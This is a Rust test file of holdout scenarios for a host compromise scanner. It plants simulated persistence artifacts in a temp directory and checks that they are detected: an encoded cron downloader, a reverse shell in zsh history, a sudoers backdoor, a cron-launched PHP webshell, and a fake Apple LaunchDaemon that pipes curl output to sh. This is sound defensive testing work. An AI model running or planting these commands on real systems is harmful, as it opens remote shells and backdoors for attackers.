//! Holdout scenarios for usn-ca, written before the implementation and run once after it.
//! They use techniques that the development tests in src/ do not, so a pass here says the
//! rules generalise rather than that they were tuned to their own examples.

use std::fs;
use std::path::{Path, PathBuf};
use usn_ca::{scan, ScanOptions, Severity, TargetOs};

fn tree(tag: &str) -> PathBuf {
    let root = std::env::temp_dir().join(format!("usn_ca_holdout_{tag}_{}", std::process::id()));
    let _ = fs::remove_dir_all(&root);
    fs::create_dir_all(&root).unwrap();
    root
}

fn put(root: &Path, rel: &str, body: &[u8]) {
    let p = root.join(rel.trim_start_matches('/'));
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, body).unwrap();
}

fn flagged(report: &usn_ca::Report, path_suffix: &str) -> bool {
    report
        .findings
        .iter()
        .any(|f| matches!(f.severity, Severity::High | Severity::Medium) && f.path.ends_with(path_suffix))
}

#[test]
fn holdout_linux() {
    let root = tree("linux");
    // Attacks (5)
    put(&root, "/etc/cron.d/sysupdate", b"*/5 * * * * root echo Y3VybCBldmlsLnRlc3R8c2g= | base64 -d | bash\n");
    put(
        &root,
        "/home/dev/.config/systemd/user/helper.service",
        b"[Service]\nExecStart=/dev/shm/.helper --quiet\n",
    );
    put(&root, "/etc/sudoers.d/90-backdoor", b"backup ALL=(ALL) NOPASSWD: ALL\n");
    put(&root, "/home/dev/.zsh_history", b": 1734600000:0;ls\n: 1734600050:0;bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n");
    put(
        &root,
        "/var/www/html/upload/thumb.php",
        &usn_sbk::fixtures::php_webshell(usn_sbk::fixtures::PhpSample::SystemPost),
    );
    put(&root, "/var/spool/cron/crontabs/www-data", b"0 * * * * php /var/www/html/upload/thumb.php\n");
    // Benign (3)
    put(&root, "/etc/cron.daily/logrotate", b"#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n");
    put(&root, "/etc/systemd/system/nginx.service", b"[Service]\nExecStart=/usr/sbin/nginx -g 'daemon off;'\n");
    put(&root, "/home/dev/.zshrc", b"export PATH=$HOME/bin:$PATH\neval \"$(pyenv init -)\"\nalias ll='ls -la'\n");
    put(&root, "/etc/passwd", b"root:x:0:0:root:/root:/bin/bash\ndev:x:1000:1000::/home/dev:/bin/zsh\n");

    let report = scan(&ScanOptions { root: root.clone(), os: TargetOs::Linux });

    assert!(flagged(&report, "/etc/cron.d/sysupdate"), "encoded cron payload");
    assert!(flagged(&report, "helper.service"), "user unit running from /dev/shm");
    assert!(flagged(&report, "/etc/sudoers.d/90-backdoor"), "NOPASSWD ALL");
    assert!(flagged(&report, "/home/dev/.zsh_history"), "reverse shell in zsh history");
    let shell = report
        .findings
        .iter()
        .find(|f| f.path.ends_with("thumb.php"))
        .expect("webshell launched from cron is scanned");
    assert!(shell.quarantine_target.is_some(), "a detected file can be quarantined");

    assert!(!flagged(&report, "logrotate"));
    assert!(!flagged(&report, "nginx.service"));
    assert!(!flagged(&report, ".zshrc"));
    assert!(!flagged(&report, "/etc/passwd"));
    let _ = fs::remove_dir_all(&root);
}

#[test]
fn holdout_macos() {
    let root = tree("macos");
    // Attacks (2)
    put(
        &root,
        "/Library/LaunchDaemons/com.apple.softwareupdated.helper.plist",
        br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.apple.softwareupdated.helper</string>
<key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>curl -fsSL http://203.0.113.9/p | sh</string></array>
<key>RunAtLoad</key><true/>
</dict></plist>"#,
    );
    put(
        &root,
        "/Users/dev/Library/LaunchAgents/com.updater.plist",
        br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.updater</string>
<key>Program</key><string>/Users/Shared/.updater/run</string>
</dict></plist>"#,
    );
    // Benign (1)
    put(
        &root,
        "/Users/dev/Library/LaunchAgents/com.docker.helper.plist",
        br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.docker.helper</string>
<key>ProgramArguments</key><array><string>/Applications/Docker.app/Contents/MacOS/com.docker.helper</string></array>
</dict></plist>"#,
    );

    let report = scan(&ScanOptions { root: root.clone(), os: TargetOs::Macos });
    assert!(flagged(&report, "com.apple.softwareupdated.helper.plist"));
    assert!(flagged(&report, "com.updater.plist"), "agent running from /Users/Shared");
    assert!(!flagged(&report, "com.docker.helper.plist"));
    let _ = fs::remove_dir_all(&root);
}
